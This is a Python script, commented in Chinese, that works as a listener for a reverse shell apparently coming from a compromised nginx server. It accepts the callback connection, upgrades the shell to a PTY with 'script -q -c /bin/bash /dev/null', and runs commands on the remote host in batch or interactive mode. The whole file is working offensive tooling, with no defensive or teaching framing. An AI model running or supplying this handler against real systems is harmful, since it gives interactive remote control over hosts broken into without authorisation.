#!/usr/bin/env python3
"""nginx TTY shell 接收端（v2：PTY 升级 + marker 严格同步）
批量: nginx_shell.py -p 4488 -b 172.17.0.1 --cmds "id;tty"
交互: nginx_shell.py -p 4488 -b 172.17.0.1
"""
import argparse, select, socket, sys, time

ap = argparse.ArgumentParser()
ap.add_argument("-p", "--port", type=int, default=4488)
ap.add_argument("-b", "--bind", default="127.0.0.1")
ap.add_argument("--cmds", default=None)
ap.add_argument("--no-pty", action="store_true")
ap.add_argument("--timeout", type=int, default=900)
a = ap.parse_args()

s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((a.bind, a.port)); s.listen(1); s.settimeout(a.timeout)
print(f"[*] 监听 {a.bind}:{a.port} ...", flush=True)
try:
    c, addr = s.accept()
except socket.timeout:
    print("[!] 超时"); sys.exit(2)
print(f"[+] SHELL 回连：{addr[0]}:{addr[1]}", flush=True)
c.setblocking(False)


def recv_until(marker, t):
    buf = b""; end = time.time() + t
    while time.time() < end:
        r, _, _ = select.select([c], [], [], 0.25)
        if r:
            try: d = c.recv(65535)
            except BlockingIOError: continue
            if not d: break
            buf += d
            if marker.encode() in buf:
                time.sleep(0.3)
                # 收尾，把残留一起读掉
                while True:
                    r2, _, _ = select.select([c], [], [], 0.15)
                    if not r2: break
                    try:
                        d2 = c.recv(65535)
                    except BlockingIOError: break
                    if not d2: break
                    buf += d2
                break
    return buf.decode(errors="replace")


def send(cmd, t=12.0):
    m = f"MARK{int(time.time()*1000)%1000000}"
    c.sendall(b"\n")
    time.sleep(0.2)
    recv_until("__never__", 0.3)          # 清空
    c.sendall(f"{cmd}\necho {m}\n".encode())
    out = recv_until(m, t)
    lines = []
    for l in out.splitlines():
        ls = l.strip()
        if not ls or m in ls:
            continue
        if ls == cmd.strip() or ls.endswith("#") or ls.endswith("$"):
            continue
        lines.append(ls)
    return lines


if not a.no_pty:
    print("[*] PTY 升级 ...", flush=True)
    c.sendall(b"script -q -c /bin/bash /dev/null\n")
    time.sleep(3.0)
    recv_until("__never__", 1.0)
    pty = send("tty", 6)
    print(f"[*] PTY: {pty[-1] if pty else '?'}", flush=True)

if a.cmds:
    for cmd in [x for x in a.cmds.split(";") if x.strip()]:
        out = send(cmd)
        print(f"\n[$] {cmd}")
        for l in out[:10]:
            print("    " + l)
    try: c.sendall(b"exit\n")
    except Exception: pass
    c.close(); s.close(); print("\n[*] 完成", flush=True); sys.exit(0)

print("[*] 交互模式：直接输入命令，Ctrl-D 退出", flush=True)
try:
    while True:
        r, _, _ = select.select([c, sys.stdin], [], [], 1.0)
        if c in r:
            try: d = c.recv(65535)
            except BlockingIOError: continue
            if not d:
                print("\n[!] 远端关闭"); break
            sys.stdout.buffer.write(d); sys.stdout.buffer.flush()
        if sys.stdin in r:
            line = sys.stdin.readline()
            if not line: break
            c.sendall(line.encode())
except KeyboardInterrupt:
    pass
finally:
    try: c.close()
    except Exception: pass
    s.close()
